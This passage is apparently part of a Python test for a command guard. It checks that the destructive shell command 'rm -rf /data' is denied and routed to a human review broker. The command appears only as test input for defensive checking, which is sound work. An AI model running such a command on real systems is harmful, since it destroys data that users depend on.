    guard._review_broker = broker
    decision = await guard.authorize("rm -rf /data")
    assert decision.allowed is False
    assert decision.reason_code == "command_review_pending"
    assert decision.workflow_request_id == "wf-42"
    assert broker.tickets == ["rm -rf /data"]
    assert len(sink.events) == 1